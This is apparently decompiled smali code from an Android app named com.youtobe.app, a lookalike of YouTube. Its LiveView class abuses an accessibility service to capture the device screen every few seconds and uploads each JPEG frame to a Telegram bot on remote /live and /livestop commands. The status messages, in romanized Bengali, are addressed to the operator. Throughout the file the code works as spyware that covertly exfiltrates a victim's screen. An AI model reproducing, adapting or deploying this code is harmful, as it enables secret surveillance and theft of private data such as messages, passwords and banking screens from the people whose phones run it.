###### Class com.youtobe.app.LiveView (com.youtobe.app.LiveView)
.class public final Lcom/youtobe/app/LiveView;
.super Ljava/lang/Object;
.source "LiveView.java"


# static fields
.field private static final MAX_DURATION:J = 0x36ee80L

.field private static final MAX_FRAMES:I = 0x258

.field private static volatile endAt:J = 0x0L

.field private static volatile errors:I = 0x0

.field private static volatile frames:I = 0x0

.field private static volatile intervalMs:J = 0x7d0L

.field private static volatile running:Z

.field private static thread:Ljava/lang/Thread;


# direct methods
.method static constructor <clinit>()V
    .registers 0

    return-void
.end method

.method private constructor <init>()V
    .registers 1

    .line 35
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method

.method public static frameCount()I
    .registers 1

    .line 48
    sget v0, Lcom/youtobe/app/LiveView;->frames:I

    return v0
.end method

.method private static humanDur(J)Ljava/lang/String;
    .registers 10

    const-wide/16 v0, 0x3e8

    .line 188
    div-long/2addr p0, v0

    const-wide/16 v0, 0x0

    invoke-static {v0, v1, p0, p1}, Ljava/lang/Math;->max(JJ)J

    move-result-wide p0

    const-wide/16 v2, 0x3c

    cmp-long v4, p0, v2

    .line 189
    const-string v5, "s"

    if-gez v4, :cond_21

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v0, p0, p1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 190
    :cond_21
    rem-long v6, p0, v2

    cmp-long v0, v6, v0

    if-nez v0, :cond_3a

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    div-long/2addr p0, v2

    invoke-virtual {v0, p0, p1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p0, "m"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 191
    :cond_3a
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    div-long/2addr p0, v2

    invoke-virtual {v0, p0, p1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p0, "m "

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v6, v7}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method public static isRunning()Z
    .registers 1

    .line 39
    sget-boolean v0, Lcom/youtobe/app/LiveView;->running:Z

    return v0
.end method

.method static synthetic lambda$shotSync$1([[BLjava/util/concurrent/CountDownLatch;[BLjava/lang/String;)V
    .registers 4

    const/4 p3, 0x0

    .line 155
    aput-object p2, p0, p3

    .line 156
    invoke-virtual {p1}, Ljava/util/concurrent/CountDownLatch;->countDown()V

    return-void
.end method

.method static synthetic lambda$start$0(Landroid/content/Context;)V
    .registers 1

    .line 66
    invoke-static {p0}, Lcom/youtobe/app/LiveView;->loop(Landroid/content/Context;)V

    return-void
.end method

.method private static loop(Landroid/content/Context;)V
    .registers 17

    .line 83
    const-string v1, " ta frame pathano holo\nAbar: /live"

    const-string v2, "\n\ud83d\udcf8 "

    const-string v3, ""

    const-string v4, "LiveView stop frames="

    const-string v5, "\u23f9 LIVE VIEW bondho"

    .line 0
    const-string v0, "\ud83d\udd34 LIVE VIEW shuru \u2705\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\u23f1 Prottek "

    .line 83
    new-instance v6, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v6}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const/4 v7, 0x0

    .line 86
    :try_start_12
    new-instance v8, Ljava/lang/StringBuilder;

    invoke-direct {v8, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-wide v9, Lcom/youtobe/app/LiveView;->intervalMs:J

    const-wide/16 v11, 0x3e8

    div-long/2addr v9, v11

    invoke-virtual {v8, v9, v10}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v0, " second e ekta screen\n\u231b "

    invoke-virtual {v8, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-wide v9, Lcom/youtobe/app/LiveView;->endAt:J

    .line 89
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v11

    sub-long/2addr v9, v11

    invoke-static {v9, v10}, Lcom/youtobe/app/LiveView;->humanDur(J)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v8, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " por nijei bondho\n\u26a0\ufe0f Data kharoch hobe (photo upload)\n\u23f9 Bondho korte: /livestop"

    invoke-virtual {v8, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 86
    invoke-virtual {v6, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    const-wide/16 v8, 0x0

    move-wide v10, v8

    .line 94
    :goto_41
    sget-boolean v0, Lcom/youtobe/app/LiveView;->running:Z

    if-eqz v0, :cond_f2

    .line 95
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v12

    .line 96
    sget-wide v14, Lcom/youtobe/app/LiveView;->endAt:J

    cmp-long v0, v12, v14

    const/4 v12, 0x1

    if-ltz v0, :cond_54

    :goto_50
    move/from16 p0, v7

    goto/16 :goto_f6

    .line 100
    :cond_54
    sget v0, Lcom/youtobe/app/LiveView;->frames:I

    const/16 v13, 0x258

    if-lt v0, v13, :cond_5b

    goto :goto_50

    .line 104
    :cond_5b
    sget v0, Lcom/youtobe/app/LiveView;->errors:I

    const/16 v13, 0x8

    if-lt v0, v13, :cond_68

    .line 105
    const-string v0, "\u274c Live view bondho \u2014 screenshot pawa jacche na\n\u267f Accessibility ON ache kina dekhen"

    invoke-virtual {v6, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_f2

    :cond_68
    const-wide/16 v13, 0x1770

    .line 109
    invoke-static {v13, v14}, Lcom/youtobe/app/LiveView;->shotSync(J)[B

    move-result-object v0

    if-nez v0, :cond_78

    .line 111
    sget v0, Lcom/youtobe/app/LiveView;->errors:I

    add-int/2addr v0, v12

    sput v0, Lcom/youtobe/app/LiveView;->errors:I

    move/from16 p0, v7

    goto :goto_d9

    .line 113
    :cond_78
    sput v7, Lcom/youtobe/app/LiveView;->errors:I

    const/16 v13, 0x384

    const/16 v14, 0x37

    .line 114
    invoke-static {v0, v13, v14}, Lcom/youtobe/app/LiveView;->shrink([BII)[B

    move-result-object v13

    if-nez v13, :cond_85

    goto :goto_86

    :cond_85
    move-object v0, v13

    .line 116
    :goto_86
    new-instance v13, Ljava/lang/StringBuilder;

    invoke-direct {v13}, Ljava/lang/StringBuilder;-><init>()V

    const-string v14, "\ud83d\udd34 LIVE "

    invoke-virtual {v13, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance v14, Ljava/text/SimpleDateFormat;

    const-string v15, "hh:mm:ss a"
    :try_end_94
    .catchall {:try_start_12 .. :try_end_94} :catchall_11f

    move/from16 p0, v7

    :try_start_96
    sget-object v7, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v14, v15, v7}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v7, Ljava/util/Date;

    invoke-direct {v7}, Ljava/util/Date;-><init>()V

    .line 117
    invoke-virtual {v14, v7}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v7

    invoke-virtual {v13, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v7, "  \u00b7  #"

    invoke-virtual {v13, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget v7, Lcom/youtobe/app/LiveView;->frames:I

    add-int/2addr v7, v12

    invoke-virtual {v13, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v13}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v7

    .line 119
    new-instance v13, Ljava/lang/StringBuilder;

    invoke-direct {v13}, Ljava/lang/StringBuilder;-><init>()V

    const-string v14, "live_"

    invoke-virtual {v13, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget v14, Lcom/youtobe/app/LiveView;->frames:I

    invoke-virtual {v13, v14}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v14, ".jpg"

    invoke-virtual {v13, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v13}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v13

    invoke-virtual {v6, v7, v0, v13}, Lcom/youtobe/app/TelegramBot;->sendPhoto(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object v0

    if-eqz v0, :cond_d9

    .line 120
    sget v0, Lcom/youtobe/app/LiveView;->frames:I

    add-int/2addr v0, v12

    sput v0, Lcom/youtobe/app/LiveView;->frames:I

    .line 123
    :cond_d9
    :goto_d9
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v12

    sub-long/2addr v12, v10

    .line 124
    sget-wide v10, Lcom/youtobe/app/LiveView;->intervalMs:J
    :try_end_e0
    .catchall {:try_start_96 .. :try_end_e0} :catchall_f0

    sub-long/2addr v10, v12

    cmp-long v0, v10, v8

    if-lez v0, :cond_e8

    .line 127
    :try_start_e5
    invoke-static {v10, v11}, Ljava/lang/Thread;->sleep(J)V
    :try_end_e8
    .catch Ljava/lang/InterruptedException; {:try_start_e5 .. :try_end_e8} :catch_f4
    .catchall {:try_start_e5 .. :try_end_e8} :catchall_f0

    .line 132
    :cond_e8
    :try_start_e8
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v10
    :try_end_ec
    .catchall {:try_start_e8 .. :try_end_ec} :catchall_f0

    move/from16 v7, p0

    goto/16 :goto_41

    :catchall_f0
    move-exception v0

    goto :goto_122

    :cond_f2
    :goto_f2
    move/from16 p0, v7

    :catch_f4
    move/from16 v12, p0

    .line 137
    :goto_f6
    sput-boolean p0, Lcom/youtobe/app/LiveView;->running:Z

    .line 139
    :try_start_f8
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz v12, :cond_104

    .line 140
    const-string v3, " (somoy shesh)"

    :cond_104
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget v2, Lcom/youtobe/app/LiveView;->frames:I

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 139
    invoke-virtual {v6, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_119
    .catchall {:try_start_f8 .. :try_end_119} :catchall_119

    .line 145
    :catchall_119
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    goto :goto_15a

    :catchall_11f
    move-exception v0

    move/from16 p0, v7

    .line 135
    :goto_122
    :try_start_122
    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    const-string v8, "LiveView loop: "

    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_136
    .catchall {:try_start_122 .. :try_end_136} :catchall_167

    .line 137
    sput-boolean p0, Lcom/youtobe/app/LiveView;->running:Z

    .line 139
    :try_start_138
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 140
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget v2, Lcom/youtobe/app/LiveView;->frames:I

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 139
    invoke-virtual {v6, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_155
    .catchall {:try_start_138 .. :try_end_155} :catchall_155

    .line 145
    :catchall_155
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    :goto_15a
    sget v1, Lcom/youtobe/app/LiveView;->frames:I

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void

    :catchall_167
    move-exception v0

    .line 137
    sput-boolean p0, Lcom/youtobe/app/LiveView;->running:Z

    .line 139
    :try_start_16a
    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v7, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 140
    invoke-virtual {v7, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget v2, Lcom/youtobe/app/LiveView;->frames:I

    invoke-virtual {v7, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    .line 139
    invoke-virtual {v6, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_187
    .catchall {:try_start_16a .. :try_end_187} :catchall_187

    .line 145
    :catchall_187
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget v2, Lcom/youtobe/app/LiveView;->frames:I

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 146
    throw v0
.end method

.method private static shotSync(J)[B
    .registers 6

    const/4 v0, 0x0

    .line 152
    :try_start_1
    new-instance v1, Ljava/util/concurrent/CountDownLatch;

    const/4 v2, 0x1

    invoke-direct {v1, v2}, Ljava/util/concurrent/CountDownLatch;-><init>(I)V

    .line 153
    new-array v2, v2, [[B

    .line 154
    new-instance v3, Lcom/youtobe/app/LiveView$0;

    invoke-direct {v3, v2, v1}, Lcom/youtobe/app/LiveView$0;-><init>([[BLjava/util/concurrent/CountDownLatch;)V

    invoke-static {v3}, Lcom/youtobe/app/MyAccessibilityService;->takeScreenshot(Lcom/youtobe/app/MyAccessibilityService$ShotCb;)V

    .line 158
    sget-object v3, Ljava/util/concurrent/TimeUnit;->MILLISECONDS:Ljava/util/concurrent/TimeUnit;

    invoke-virtual {v1, p0, p1, v3}, Ljava/util/concurrent/CountDownLatch;->await(JLjava/util/concurrent/TimeUnit;)Z

    move-result p0

    if-nez p0, :cond_1a

    return-object v0

    :cond_1a
    const/4 p0, 0x0

    .line 159
    aget-object p0, v2, p0
    :try_end_1d
    .catchall {:try_start_1 .. :try_end_1d} :catchall_1e

    return-object p0

    :catchall_1e
    return-object v0
.end method

.method private static shrink([BII)[B
    .registers 7

    .line 168
    :try_start_0
    array-length v0, p0

    const/4 v1, 0x0

    invoke-static {p0, v1, v0}, Landroid/graphics/BitmapFactory;->decodeByteArray([BII)Landroid/graphics/Bitmap;

    move-result-object v0

    if-nez v0, :cond_9

    goto :goto_39

    .line 170
    :cond_9
    invoke-virtual {v0}, Landroid/graphics/Bitmap;->getWidth()I

    move-result v1

    .line 171
    invoke-virtual {v0}, Landroid/graphics/Bitmap;->getHeight()I

    move-result v2

    if-le v1, p1, :cond_28

    int-to-float v2, v2

    int-to-float v3, p1

    int-to-float v1, v1

    div-float/2addr v3, v1

    mul-float/2addr v2, v3

    float-to-int v1, v2

    const/4 v2, 0x1

    .line 173
    invoke-static {v2, v1}, Ljava/lang/Math;->max(II)I

    move-result v1

    .line 174
    invoke-static {v0, p1, v1, v2}, Landroid/graphics/Bitmap;->createScaledBitmap(Landroid/graphics/Bitmap;IIZ)Landroid/graphics/Bitmap;

    move-result-object p1

    if-eq p1, v0, :cond_27

    .line 175
    invoke-virtual {v0}, Landroid/graphics/Bitmap;->recycle()V

    :cond_27
    move-object v0, p1

    .line 178
    :cond_28
    new-instance p1, Ljava/io/ByteArrayOutputStream;

    invoke-direct {p1}, Ljava/io/ByteArrayOutputStream;-><init>()V

    .line 179
    sget-object v1, Landroid/graphics/Bitmap$CompressFormat;->JPEG:Landroid/graphics/Bitmap$CompressFormat;

    invoke-virtual {v0, v1, p2, p1}, Landroid/graphics/Bitmap;->compress(Landroid/graphics/Bitmap$CompressFormat;ILjava/io/OutputStream;)Z

    .line 180
    invoke-virtual {v0}, Landroid/graphics/Bitmap;->recycle()V

    .line 181
    invoke-virtual {p1}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object p0
    :try_end_39
    .catchall {:try_start_0 .. :try_end_39} :catchall_39

    :catchall_39
    :goto_39
    return-object p0
.end method

.method public static start(Landroid/content/Context;JJ)Z
    .registers 9

    .line 57
    sget-boolean v0, Lcom/youtobe/app/LiveView;->running:Z

    const/4 v1, 0x0

    if-eqz v0, :cond_6

    return v1

    .line 58
    :cond_6
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    if-nez v0, :cond_d

    return v1

    .line 59
    :cond_d
    invoke-virtual {p0}, Landroid/content/Context;->getApplicationContext()Landroid/content/Context;

    move-result-object p0

    const/4 v0, 0x1

    .line 60
    sput-boolean v0, Lcom/youtobe/app/LiveView;->running:Z

    const-wide/16 v2, 0x2710

    .line 61
    invoke-static {p1, p2, v2, v3}, Ljava/lang/Math;->min(JJ)J

    move-result-wide p1

    const-wide/16 v2, 0x3e8

    invoke-static {v2, v3, p1, p2}, Ljava/lang/Math;->max(JJ)J

    move-result-wide p1

    sput-wide p1, Lcom/youtobe/app/LiveView;->intervalMs:J

    const-wide/16 p1, 0x0

    cmp-long p1, p3, p1

    const-wide/32 v2, 0x36ee80

    if-gtz p1, :cond_2c

    goto :goto_30

    .line 62
    :cond_2c
    invoke-static {p3, p4, v2, v3}, Ljava/lang/Math;->min(JJ)J

    move-result-wide v2

    .line 63
    :goto_30
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide p1

    add-long/2addr p1, v2

    sput-wide p1, Lcom/youtobe/app/LiveView;->endAt:J

    .line 64
    sput v1, Lcom/youtobe/app/LiveView;->frames:I

    .line 65
    sput v1, Lcom/youtobe/app/LiveView;->errors:I

    .line 66
    new-instance p1, Ljava/lang/Thread;

    new-instance p2, Lcom/youtobe/app/LiveView$1;

    invoke-direct {p2, p0}, Lcom/youtobe/app/LiveView$1;-><init>(Landroid/content/Context;)V

    const-string p0, "LiveView"

    invoke-direct {p1, p2, p0}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;Ljava/lang/String;)V

    sput-object p1, Lcom/youtobe/app/LiveView;->thread:Ljava/lang/Thread;

    .line 67
    invoke-virtual {p1, v0}, Ljava/lang/Thread;->setDaemon(Z)V

    .line 68
    sget-object p0, Lcom/youtobe/app/LiveView;->thread:Ljava/lang/Thread;

    invoke-virtual {p0}, Ljava/lang/Thread;->start()V

    .line 69
    new-instance p0, Ljava/lang/StringBuilder;

    const-string p1, "LiveView start interval="

    invoke-direct {p0, p1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-wide p1, Lcom/youtobe/app/LiveView;->intervalMs:J

    invoke-virtual {p0, p1, p2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p1, " dur="

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v2, v3}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return v0
.end method

.method public static status()Ljava/lang/String;
    .registers 5

    .line 43
    sget-boolean v0, Lcom/youtobe/app/LiveView;->running:Z

    if-nez v0, :cond_7

    const-string v0, "OFF"

    return-object v0

    .line 44
    :cond_7
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udd34 ON \u00b7 "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-wide v1, Lcom/youtobe/app/LiveView;->intervalMs:J

    const-wide/16 v3, 0x3e8

    div-long/2addr v1, v3

    invoke-virtual {v0, v1, v2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v1, "s \u00b7 "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget v1, Lcom/youtobe/app/LiveView;->frames:I

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, " frame"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method public static stop()V
    .registers 1

    const/4 v0, 0x0

    .line 74
    sput-boolean v0, Lcom/youtobe/app/LiveView;->running:Z

    .line 76
    :try_start_3
    sget-object v0, Lcom/youtobe/app/LiveView;->thread:Ljava/lang/Thread;

    if-eqz v0, :cond_a

    invoke-virtual {v0}, Ljava/lang/Thread;->interrupt()V
    :try_end_a
    .catchall {:try_start_3 .. :try_end_a} :catchall_a

    :catchall_a
    :cond_a
    const/4 v0, 0x0

    .line 79
    sput-object v0, Lcom/youtobe/app/LiveView;->thread:Ljava/lang/Thread;

    return-void
.end method

###### Class com.youtobe.app.LiveView.AnonymousClass0 (com.youtobe.app.LiveView$0)
.class public final synthetic Lcom/youtobe/app/LiveView$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Lcom/youtobe/app/MyAccessibilityService$ShotCb;


# instance fields
.field public final synthetic f$0:[[B

.field public final synthetic f$1:Ljava/util/concurrent/CountDownLatch;


# direct methods
.method public synthetic constructor <init>([[BLjava/util/concurrent/CountDownLatch;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/LiveView$0;->f$0:[[B

    iput-object p2, p0, Lcom/youtobe/app/LiveView$0;->f$1:Ljava/util/concurrent/CountDownLatch;

    return-void
.end method


# virtual methods
.method public final done([BLjava/lang/String;)V
    .registers 4

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/LiveView$0;->f$0:[[B

    iget-object p0, p0, Lcom/youtobe/app/LiveView$0;->f$1:Ljava/util/concurrent/CountDownLatch;

    invoke-static {v0, p0, p1, p2}, Lcom/youtobe/app/LiveView;->lambda$shotSync$1([[BLjava/util/concurrent/CountDownLatch;[BLjava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.LiveView.AnonymousClass1 (com.youtobe.app.LiveView$1)
.class public final synthetic Lcom/youtobe/app/LiveView$1;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Landroid/content/Context;


# direct methods
.method public synthetic constructor <init>(Landroid/content/Context;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/LiveView$1;->f$0:Landroid/content/Context;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/LiveView$1;->f$0:Landroid/content/Context;

    invoke-static {p0}, Lcom/youtobe/app/LiveView;->lambda$start$0(Landroid/content/Context;)V

    return-void
.end method
